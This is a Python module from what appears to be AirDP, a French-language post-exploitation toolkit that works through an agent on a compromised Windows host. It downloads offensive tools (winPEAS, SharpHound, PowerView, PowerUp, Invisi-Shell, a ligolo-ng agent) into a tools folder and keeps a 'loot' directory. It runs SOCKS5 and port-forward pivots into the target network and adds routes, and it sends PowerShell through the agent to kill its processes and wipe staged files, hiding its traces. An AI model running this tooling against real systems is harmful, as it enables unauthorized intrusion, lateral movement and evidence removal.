import json
import os
import select
import shutil
import socket
import struct
import subprocess
import sys
import threading
import time
from pathlib import Path

from .agent import AgentClient
from .util import BASE, PROJECT_DIR, ensure_dirs, pid_alive, ps_quote as _ps_quote, read_json, session_dir, write_json_atomic


def loot_files():
    d = BASE / "loot"
    if not d.is_dir():
        return []
    out = []
    for f in sorted(d.iterdir(), key=lambda x: x.stat().st_mtime, reverse=True):
        if f.is_file():
            out.append(f)
    return out


def modules_info():
    tools = PROJECT_DIR / "tools"
    items = [
        ("agent ligolo", tools / "agent.exe"),
        ("airdp-agentd", tools / "airdp-agentd.exe"),
        ("airdp-native", tools / "airdp-native.exe"),
        ("airdp-relay", tools / "airdp-relay.exe"),
        ("InvisiShellProfiler", tools / "InvisiShellProfiler.dll"),
        ("PowerView", tools / "modules" / "PowerView.ps1"),
        ("PowerUp", tools / "modules" / "PowerUp.ps1"),
        ("winPEAS", tools / "winpeas.exe"),
        ("SharpHound zip", tools / "sharphound.zip"),
    ]
    rows = []
    for name, p in items:
        if p.is_file() and p.stat().st_size > 0:
            rows.append((name, str(p), p.stat().st_size, True))
        else:
            rows.append((name, str(p), 0, False))
    return rows


def portfwd_file(target):
    return session_dir(target) / "portfwd.json"


def _load_portfwd(target):
    data = read_json(portfwd_file(target), []) or []
    if not isinstance(data, list):
        return []
    out = []
    for e in data:
        if pid_alive(e.get("pid")):
            out.append(e)
    write_json_atomic(portfwd_file(target), out)
    return out


def _pipe_tunnel(conn, tun):
    def local_to_tunnel():
        try:
            while True:
                data = conn.recv(65536)
                if not data:
                    break
                tun.sendall(data)
        except Exception:
            pass
        finally:
            try:
                tun.close(wait=False)
            except Exception:
                pass

    t = threading.Thread(target=local_to_tunnel, daemon=True)
    t.start()
    try:
        while True:
            data = tun.recv()
            if not data:
                break
            conn.sendall(data)
    except Exception:
        pass
    finally:
        try:
            conn.close()
        except Exception:
            pass
        try:
            tun.close(wait=False)
        except Exception:
            pass


def run_portfwd(target, lport, dest_host, dest_port, host="127.0.0.1"):
    from . import tunnel
    from .agent import AgentClient

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((host, int(lport)))
    srv.listen(64)

    def handle(conn):
        tun = None
        try:
            client = AgentClient(target)
            tun = tunnel.open_tcp(client, dest_host, int(dest_port), timeout=15.0)
        except Exception:
            try:
                conn.close()
            except Exception:
                pass
            if tun is not None:
                try:
                    tun.close(wait=False)
                except Exception:
                    pass
            return
        _pipe_tunnel(conn, tun)

    try:
        while True:
            c, _ = srv.accept()
            threading.Thread(target=handle, args=(c,), daemon=True).start()
    finally:
        try:
            srv.close()
        except Exception:
            pass


def start_portfwd(target, lport, dest):
    lport = int(lport)
    if ":" not in dest:
        raise RuntimeError("destination must be host:port")
    dest_host, dest_port_s = dest.rsplit(":", 1)
    dest_host = dest_host.strip("[]")
    try:
        dest_port = int(dest_port_s)
    except Exception:
        raise RuntimeError("destination port must be numeric")
    if not dest_host or dest_port <= 0 or dest_port > 65535:
        raise RuntimeError("invalid destination")
    entries = _load_portfwd(target)
    for e in entries:
        if e.get("lport") == lport:
            raise RuntimeError(f"port {lport} already forwarded (pid={e.get('pid')})")
    p = subprocess.Popen(
        [sys.executable, str(PROJECT_DIR / "airdp"), "_portfwd", target, str(lport), dest_host, str(dest_port)],
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        start_new_session=True,
    )
    time.sleep(0.3)
    if p.poll() is not None:
        raise RuntimeError("portfwd daemon exited immediately")
    entries.append({"lport": lport, "dest": f"{dest_host}:{dest_port}", "pid": p.pid, "started": time.time()})
    write_json_atomic(portfwd_file(target), entries)
    return entries[-1]


def stop_portfwd(target, lport):
    entries = _load_portfwd(target)
    keep = []
    stopped = False
    for e in entries:
        if int(e.get("lport")) == int(lport):
            pid = e.get("pid")
            if pid and pid_alive(pid):
                try:
                    os.killpg(int(pid), 15)
                except Exception:
                    try:
                        os.kill(int(pid), 15)
                    except Exception:
                        pass
            stopped = True
        else:
            keep.append(e)
    write_json_atomic(portfwd_file(target), keep)
    return stopped


def stop_all_portfwd(target):
    for e in _load_portfwd(target):
        pid = e.get("pid")
        if pid and pid_alive(pid):
            try:
                os.killpg(int(pid), 15)
            except Exception:
                pass
    write_json_atomic(portfwd_file(target), [])


def route_list():
    r = subprocess.run(["ip", "route", "show"], capture_output=True, text=True)
    return r.stdout.strip()


def route_add(cidr, dev="airdp"):
    r = subprocess.run(["sudo", "ip", "route", "add", cidr, "dev", dev])
    return r.returncode


def route_del(cidr, dev="airdp"):
    r = subprocess.run(["sudo", "ip", "route", "del", cidr, "dev", dev])
    return r.returncode


def clean_windows(target, all=False):
    client = AgentClient(target)
    if not client.alive(max_age=10.0):
        raise RuntimeError("Windows agent is not responding")
    cmd = (
        "$tmp = $env:TEMP; "
        "Remove-Item -LiteralPath (Join-Path $tmp 'winpeas.exe') -Force -ErrorAction SilentlyContinue; "
        "Remove-Item -LiteralPath (Join-Path $tmp 'sharphound.zip') -Force -ErrorAction SilentlyContinue; "
        "Remove-Item -Path (Join-Path $tmp 'sharphound') -Recurse -Force -ErrorAction SilentlyContinue; "
        "Remove-Item -Path (Join-Path $tmp 'airdp_bh_*') -Recurse -Force -ErrorAction SilentlyContinue; "
        "Get-ChildItem -LiteralPath $tmp -Filter 'airdp_*run.bat' -ErrorAction SilentlyContinue | Remove-Item -Force -ErrorAction SilentlyContinue; "
    )
    if all:
        stage_path = "%TEMP%\\airdp"
        try:
            stf = session_dir(target) / "share" / "stage.txt"
            if stf.exists():
                stage_path = stf.read_text(errors="replace").strip() or stage_path
        except Exception:
            pass
        qstage = _ps_quote(stage_path)
        cmd += (
            "Get-Process -Name airdp-agent,airdp-agentd,airdp-relay -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue; "
            "Start-Sleep -Milliseconds 150; "
            "$stg = [Environment]::ExpandEnvironmentVariables(" + qstage + "); "
            "Remove-Item -LiteralPath $stg -Recurse -Force -ErrorAction SilentlyContinue; "
            "Remove-Item -Path (Join-Path $tmp 'airdp') -Recurse -Force -ErrorAction SilentlyContinue; "
            "Remove-Item -LiteralPath (Join-Path $tmp 'airdp-agent.exe') -Force -ErrorAction SilentlyContinue; "
            "Remove-Item -LiteralPath (Join-Path $tmp 'airdp-agentd.exe') -Force -ErrorAction SilentlyContinue; "
            "Remove-Item -LiteralPath (Join-Path $tmp 'airdp-native.exe') -Force -ErrorAction SilentlyContinue; "
            "Remove-Item -LiteralPath (Join-Path $tmp 'airdp-psworker.ps1') -Force -ErrorAction SilentlyContinue; "
            "Remove-Item -LiteralPath (Join-Path $tmp 'airdp-relay.exe') -Force -ErrorAction SilentlyContinue; "
            "Get-ChildItem -LiteralPath $tmp -Filter 'airdp_*' -ErrorAction SilentlyContinue | Remove-Item -Recurse -Force -ErrorAction SilentlyContinue; "
        )
    cmd += "Write-Output 'CLEAN_OK'"
    resp = client.exec(cmd, timeout=60.0)
    if not resp.get("ok"):
        raise RuntimeError(resp.get("err") or "clean failed")


def update_modules():
    import urllib.request
    import zipfile
    import tempfile

    tools = PROJECT_DIR / "tools"
    tools.mkdir(parents=True, exist_ok=True)
    (tools / "modules").mkdir(parents=True, exist_ok=True)
    results = []

    def dl(url, dest):
        req = urllib.request.Request(url, headers={"User-Agent": "AirDP"})
        with urllib.request.urlopen(req, timeout=120) as r, open(dest, "wb") as f:
            shutil.copyfileobj(r, f)

    items = [
        ("winpeas", "https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEASx64.exe", tools / "winpeas.exe"),
        ("sharphound", "https://github.com/BloodHoundAD/SharpHound/releases/download/v1.1.1/SharpHound-v1.1.1.zip", tools / "sharphound.zip"),
        ("InvisiShellProfiler", "https://raw.githubusercontent.com/OmerYa/Invisi-Shell/master/build/x64/Release/InvisiShellProfiler.dll", tools / "InvisiShellProfiler.dll"),
        ("PowerView", "https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1", tools / "modules" / "PowerView.ps1"),
        ("PowerUp", "https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Privesc/PowerUp.ps1", tools / "modules" / "PowerUp.ps1"),
    ]
    for name, url, dest in items:
        try:
            dl(url, dest)
            results.append((name, True, f"{dest.stat().st_size} octets"))
        except Exception as e:
            results.append((name, False, str(e)))
    try:
        tmp = Path(tempfile.mkdtemp(prefix="airdp-agentdl-"))
        z = tmp / "agent.zip"
        dl("https://github.com/nicocha30/ligolo-ng/releases/download/v0.9.2/ligolo-ng_agent_0.9.2_windows_amd64.zip", z)
        with zipfile.ZipFile(z) as zf:
            for n in zf.namelist():
                if n.lower().endswith("agent.exe"):
                    with zf.open(n) as src, open(tools / "agent.exe", "wb") as dst:
                        shutil.copyfileobj(src, dst)
        shutil.rmtree(tmp, ignore_errors=True)
        results.append(("ligolo-agent", True, f"{(tools / 'agent.exe').stat().st_size} octets"))
    except Exception as e:
        results.append(("ligolo-agent", False, str(e)))
    if shutil.which("go"):
        try:
            r = subprocess.run(
                ["go", "build", "-o", str(tools / "airdp-relay.exe"), "./relay/airdp-relay.go"],
                cwd=str(PROJECT_DIR),
                env={**os.environ, "GOOS": "windows", "GOARCH": "amd64"},
                capture_output=True,
                text=True,
                timeout=120,
            )
            results.append(("airdp-relay", r.returncode == 0, "rebuild go" if r.returncode == 0 else r.stderr[-200:]))
        except Exception as e:
            results.append(("airdp-relay", False, str(e)))
        try:
            r = subprocess.run(
                ["go", "build", "-o", str(tools / "airdp-agentd.exe"), "./relay/agentd"],
                cwd=str(PROJECT_DIR),
                env={**os.environ, "GOOS": "windows", "GOARCH": "amd64"},
                capture_output=True,
                text=True,
                timeout=120,
            )
            results.append(("airdp-agentd", r.returncode == 0, "rebuild go" if r.returncode == 0 else r.stderr[-200:]))
        except Exception as e:
            results.append(("airdp-agentd", False, str(e)))
        try:
            r = subprocess.run(
                ["go", "build", "-o", str(tools / "airdp-native.exe"), "./relay/nativeworker"],
                cwd=str(PROJECT_DIR),
                env={**os.environ, "GOOS": "windows", "GOARCH": "amd64"},
                capture_output=True,
                text=True,
                timeout=120,
            )
            results.append(("airdp-native", r.returncode == 0, "rebuild go" if r.returncode == 0 else r.stderr[-200:]))
        except Exception as e:
            results.append(("airdp-native", False, str(e)))
    return results


def socks_pid_file(target):
    return session_dir(target) / "socks5.pid"


def run_socks5(target, port=1080, host="127.0.0.1"):
    from . import tunnel
    from .agent import AgentClient

    pf = socks_pid_file(target)
    pf.parent.mkdir(parents=True, exist_ok=True)
    pf.write_text(str(os.getpid()))

    def handle(conn):
        tun = None
        try:
            hdr = conn.recv(2)
            if len(hdr) < 2 or hdr[0] != 5:
                conn.close()
                return
            nm = hdr[1]
            _methods = conn.recv(nm) if nm else b""
            conn.sendall(b"\x05\x00")
            req = conn.recv(4)
            if len(req) < 4 or req[0] != 5 or req[1] != 1:
                conn.sendall(b"\x05\x07\x00\x01\x00\x00\x00\x00\x00\x00")
                conn.close()
                return
            atyp = req[3]
            if atyp == 1:
                raw = conn.recv(4)
                if len(raw) < 4:
                    conn.close()
                    return
                addr = socket.inet_ntoa(raw)
            elif atyp == 3:
                ln = conn.recv(1)
                if not ln:
                    conn.close()
                    return
                raw = conn.recv(ln[0])
                addr = raw.decode(errors="replace")
            elif atyp == 4:
                raw = conn.recv(16)
                if len(raw) < 16:
                    conn.close()
                    return
                addr = socket.inet_ntop(socket.AF_INET6, raw)
            else:
                conn.close()
                return
            port_bytes = conn.recv(2)
            if len(port_bytes) < 2:
                conn.close()
                return
            rport = struct.unpack("!H", port_bytes)[0]
            try:
                tun = tunnel.open_tcp(AgentClient(target), addr, rport, timeout=15.0)
            except Exception:
                conn.sendall(b"\x05\x05\x00\x01\x00\x00\x00\x00\x00\x00")
                conn.close()
                return
            conn.sendall(b"\x05\x00\x00\x01\x00\x00\x00\x00\x00\x00")
            _pipe_tunnel(conn, tun)
        except Exception:
            pass
        finally:
            try:
                conn.close()
            except Exception:
                pass
            if tun is not None:
                try:
                    tun.close(wait=False)
                except Exception:
                    pass

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((host, int(port)))
    srv.listen(64)
    try:
        while True:
            c, _ = srv.accept()
            threading.Thread(target=handle, args=(c,), daemon=True).start()
    finally:
        try:
            if pf.read_text().strip() == str(os.getpid()):
                pf.unlink()
        except Exception:
            pass


def start_socks5(target, port=1080):
    pf = socks_pid_file(target)
    try:
        if pf.exists() and pid_alive(int(pf.read_text().strip())):
            return int(pf.read_text().strip())
    except Exception:
        pass
    p = subprocess.Popen(
        [sys.executable, str(PROJECT_DIR / "airdp"), "_socksd", target, str(port)],
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        start_new_session=True,
    )
    time.sleep(0.3)
    if p.poll() is not None:
        raise RuntimeError("SOCKS5 server failed to start")
    return p.pid


def stop_socks5(target):
    pf = socks_pid_file(target)
    try:
        pid = int(pf.read_text().strip())
        if pid_alive(pid):
            os.killpg(pid, 15)
    except Exception:
        pass
    try:
        pf.unlink()
    except Exception:
        pass


def doctor(target=None):
    from . import rdp
    from .util import parse_target

    print("=== AirDP doctor ===")
    # Dépendances Python
    try:
        import cryptography
        print(f"[OK] cryptography: {cryptography.__version__}")
    except ImportError:
        print("[FAIL] cryptography: absent (pip install cryptography)")
    for mod, label in [
        ("prompt_toolkit", "prompt_toolkit (complétion/historique)"),
        ("pexpect", "pexpect (pivot ligolo)"),
        ("impacket", "impacket (transferts SMB)"),
    ]:
        try:
            m = __import__(mod)
            v = getattr(m, "__version__", getattr(m, "version", "?"))
            print(f"[OK] {label}: {v}")
        except ImportError:
            print(f"[WARN] {label}: absent (pip install {mod})")
    for name, binname in [
        ("xfreerdp", os.environ.get("AIRDP_FREERDP") or shutil.which("xfreerdp3") or shutil.which("xfreerdp")),
        ("nxc", shutil.which("nxc") or shutil.which("netexec")),
        ("Xvfb", shutil.which("Xvfb")),
        ("xdotool", shutil.which("xdotool")),
        ("xclip", shutil.which("xclip")),
        ("import", shutil.which("import")),
        ("socat", shutil.which("socat")),
    ]:
        print(f"[{'OK' if binname else 'WARN'}] {name}: {binname or 'absent'}")
    print(f"[{'OK' if os.geteuid() == 0 else 'INFO'}] uid={os.geteuid()}")
    for name, path, size, ok in modules_info():
        print(f"[{'OK' if ok else 'WARN'}] {name}: {path}" + (f" ({size} octets)" if ok else " manquant"))
    tun = subprocess.run(["ip", "-br", "addr", "show", "tun0"], capture_output=True, text=True)
    print(f"[{'OK' if tun.returncode == 0 and tun.stdout.strip() else 'WARN'}] VPN tun0: {tun.stdout.strip() or 'absent'}")
    if target:
        try:
            info = parse_target(target)
            s = socket.socket()
            s.settimeout(2)
            s.connect((info["host"], info["port"]))
            s.close()
            print(f"[OK] TCP {info['host']}:{info['port']} joignable")
        except Exception as e:
            print(f"[WARN] TCP cible: {e}")
        try:
            from .cli import _print_status

            _print_status(target)
        except Exception as e:
            print(f"[WARN] statut session: {e}")

def journal_plain_file(target):
    return session_dir(target) / "journal.jsonl"


def journal_enc_file(target):
    return session_dir(target) / "journal.enc.json"


def encrypt_journal(target, password=None, delete_plain=False):
    from . import vault as vaultmod

    plain = journal_plain_file(target)
    if not plain.exists():
        return False, 0, journal_enc_file(target)
    data = plain.read_bytes()
    blob = vaultmod.encrypt_blob(data, password=password)
    enc = journal_enc_file(target)
    write_json_atomic(enc, blob)
    try:
        os.chmod(enc, 0o600)
    except Exception:
        pass
    if delete_plain:
        try:
            plain.unlink()
        except Exception:
            pass
    return True, len(data), enc


def decrypt_journal_text(target, password=None):
    from . import vault as vaultmod

    enc = journal_enc_file(target)
    if not enc.exists():
        return None
    blob = read_json(enc, {}) or {}
    raw = vaultmod.decrypt_blob(blob, password=password)
    return raw.decode("utf-8", "replace")

